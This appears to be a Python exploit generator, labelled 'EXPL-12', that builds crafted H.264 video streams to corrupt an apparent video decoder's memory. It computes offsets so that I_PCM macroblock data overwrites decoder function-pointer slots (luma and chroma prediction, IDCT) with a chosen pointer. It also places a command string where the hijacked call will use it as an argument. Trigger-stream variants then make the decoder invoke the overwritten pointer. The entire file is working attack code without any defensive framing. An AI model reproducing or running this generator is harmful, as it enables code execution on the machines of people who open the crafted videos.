"""EXPL-12 generator (gen4): delta-driven R2 pair with slot union and trigger variants.

Slots triggered by a single I16-MB at kp (mode 2 DC->DC_128, chroma 0 DC->DC_128, no neighbours):
  I16_6   ctx+325624  pGetI16x16LumaPredFunc[6]  rcx = pPred[0] = pd0 + 5120*A + 16*X   (cmd in luma row 0)
  Chr_6   ctx+325792  pGetIChromaPredFunc[6]     rcx = pPred[1] / pPred[2]              (cmd in Cb row 0 / Cr row 0)
  IdctFour ctx+325808 pIdctFourResAddPredFunc    rcx = pPred[0], called 4x                (cmd in luma row 0)
For a delta (ctx - pd0 of the buffer the crafted frame lands in) any offset off with
  s = delta + off; t = s & ~15; (t % 320) <= 240; A = t // 5120 < 543; X = (t % 320)//16;
  R = (t // 320) % 16; slotOff = s - t
gives a luma plan: MB kp = A*16+X, row R of its I_PCM block holds the 8-byte pointer at slotOff.

A = prefix(SPS,PPS,subsetSPS H,IDR) + PCM@0 (cmd only) + PCM@kp (cmd + ptr)
B variants:
  trig=base  : base.264 itself (its IDR MB0 is I16 DC_128 -> slot6(pd0) with cmd at row0)
  trig=slice : bare I16-slice NAL (no prefix), decoded under the H already active from A
  trig=full  : full stream (prefix with same H + I16 slice)  [also has IDR: MB0 calls slot6(pd0)]
"""
import sys, os
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import mkpoc_b as M, bits

SLOT = {
    'I16_6': 325624, 'Chr_6': 325792, 'IdctFour': 325808,
    'I16_5': 325616, 'I16_4': 325608, 'IdctRes': 325800,
}

def plan(delta, off, Hmax=543):
    s = delta + off
    if s < 0 or s % 8: return None
    t = s & ~15
    if (t % 320) > 240: return None
    A = t // 5120
    if A >= Hmax: return None
    X = (t % 320) // 16
    if (t - 5120 * A - 16 * X) % 320: return None
    R = ((t - 5120 * A - 16 * X) // 320) % 16
    return dict(A=A, X=X, R=R, slotOff=s - t, kp=A * 16 + X, H=A + 1, delta=delta, off=off)

def choose(delta, slots=('I16_6', 'Chr_6', 'IdctFour'), Hmax=543):
    """Pick the first planable slot in priority order. Returns (slot, plan) or None."""
    for nm in slots:
        p = plan(delta, SLOT[nm], Hmax)
        if p is None: continue
        p['slot'] = nm
        return nm, p
    return None

def _split(f):
    b = open(f, 'rb').read()
    j = b.find(b'\x00\x00\x00\x01\x74')
    return b[:j], b[j:]

def build(base, delta, cmd, ptr, outprefix, slot=None, Hmode='min', deblock=0, trigprefix=False, H=543, bvariant='full'):
    sel = choose(delta) if slot is None else (slot, plan(delta, SLOT[slot], 543))
    if sel is None or sel[1] is None: return None
    nm, p = sel
    A, X, R, sOff, kp = p['A'], p['X'], p['R'], p['slotOff'], p['kp']
    UseH = (A + 1) if Hmode == 'min' else min(H, 543)
    if UseH > 543: UseH = 543
    cb = (cmd + '\0').encode()[:16]
    def payload(withptr):
        pl = bytearray(384)
        pl[0:len(cb)] = cb
        pl[256:256 + min(8, len(cb))] = cb[:8]
        pl[320:320 + min(8, len(cb))] = cb[:8]
        if withptr:
            for j in range(8):
                pl[R * 16 + sOff + j] = (ptr >> (8 * j)) & 0xff
        return bytes(pl)
    t1, t2, t3 = outprefix + '.t1', outprefix + '.t2', outprefix + '.t3'
    _build_var(base, UseH, 0, [('pcm', {'payload': payload(False)})], t1, True, deblock)
    _build_var(base, UseH, kp, [('pcm', {'payload': payload(True)})], t2, False, deblock)
    _build_var(base, UseH, kp, [('i16', {'mode': 2, 'cbp_idx': 0, 'chroma': 0})], t3, trigprefix, deblock, with_idr=bvariant != 'noidr')
    pre, n1 = _split(t1)
    Abytes = pre + n1 + open(t2, 'rb').read()
    if bvariant == 'bare':
        Bbytes = _split(t3)[1]
    else:
        Bbytes = open(t3, 'rb').read()
    open(outprefix + '_A.264', 'wb').write(Abytes)
    open(outprefix + '_B.264', 'wb').write(Bbytes)
    for f in (t1, t2, t3):
        try: os.remove(f)
        except OSError: pass
    return dict(slot=nm, A=A, X=X, R=R, slotOff=sOff, kp=kp, H=UseH, delta=delta,
                a_len=len(Abytes), b_len=len(Bbytes), pred_off=5120 * A + 16 * X)

def _build_var(src, H, first_mb, mbs, outpath, with_prefix, disable_deblock, with_idr=True):
    b = open(src, 'rb').read()
    ns = M.split_nals(b)
    sps = [d for t, h, d in ns if t == 7][0]
    pps = [d for t, h, d in ns if t == 8][0]
    idr = [d for t, h, d in ns if t == 5][0]
    sp = M.read_sps_basic(sps)
    fn, idrp = M.read_idr_hdr(idr, sp['l2fnm4'], sp['poct'], sp['poclsb'])
    out = bytearray()
    if with_prefix:
        out += b'\x00\x00\x00\x01' + bytes([0x67]) + sps
        out += b'\x00\x00\x00\x01' + bytes([0x68]) + pps
        w2 = bits.W(); w2.u(83, 8); w2.u(0xC0, 8); w2.u(10, 8)
        w2.ue(0); w2.ue(1); w2.ue(0); w2.ue(0); w2.u(0, 1); w2.u(0, 1)
        w2.ue(sp['l2fnm4']); w2.ue(sp['poct'])
        if sp['poct'] == 0: w2.ue(sp['poclsb'])
        w2.ue(sp['mr']); w2.u(1, 1); w2.ue(sp['w']); w2.ue(H - 1)
        w2.u(1, 1); w2.u(sp['d8'], 1); w2.u(0, 1); w2.u(0, 1)
        w2.u(0, 1); w2.u(0, 2); w2.u(0, 1); w2.u(1, 2); w2.u(0, 1); w2.u(1, 1)
        w2.u(0, 1)
        rbsp = w2.bytes() + b'\x80'
        out += b'\x00\x00\x00\x01' + bytes([0x6F]) + bits.esc(rbsp)
        out += b'\x00\x00\x00\x01' + bytes([0x65]) + idr
    if first_mb is not None:
        w = bits.W()
        w.ue(first_mb); w.ue(2); w.ue(0)
        w.u(fn, sp['l2fnm4'] + 4); w.ue(idrp)
        w.u(0, 1); w.u(0, 1)
        w.se(-4); w.ue(disable_deblock)
        if disable_deblock != 1:
            w.se(0); w.se(0)
        for kind, kw in mbs:
            M.write_mb(w, kind, kw)
        w.bits.append(1)
        while len(w.bits) % 8: w.bits.append(0)
        hb = bytes(int(''.join(map(str, w.bits[i:i + 8])), 2) for i in range(0, len(w.bits), 8))
        out += b'\x00\x00\x00\x01' + bytes([0x74]) + bytes([0x40, 0x80, 0x04]) + bits.esc(hb)
    open(outpath, 'wb').write(bytes(out))
    return len(out)

if __name__ == '__main__':
    base, delta, cmd, ptr, out = sys.argv[1], int(sys.argv[2]), sys.argv[3], int(sys.argv[4], 16), sys.argv[5]
    slot = sys.argv[6] if len(sys.argv) > 6 and sys.argv[6] != '-' else None
    trigprefix = len(sys.argv) > 7 and sys.argv[7] == '1'
    db = int(sys.argv[8]) if len(sys.argv) > 8 else 0
    print(build(base, delta, cmd, ptr, out, slot=slot, trigprefix=trigprefix, deblock=db))
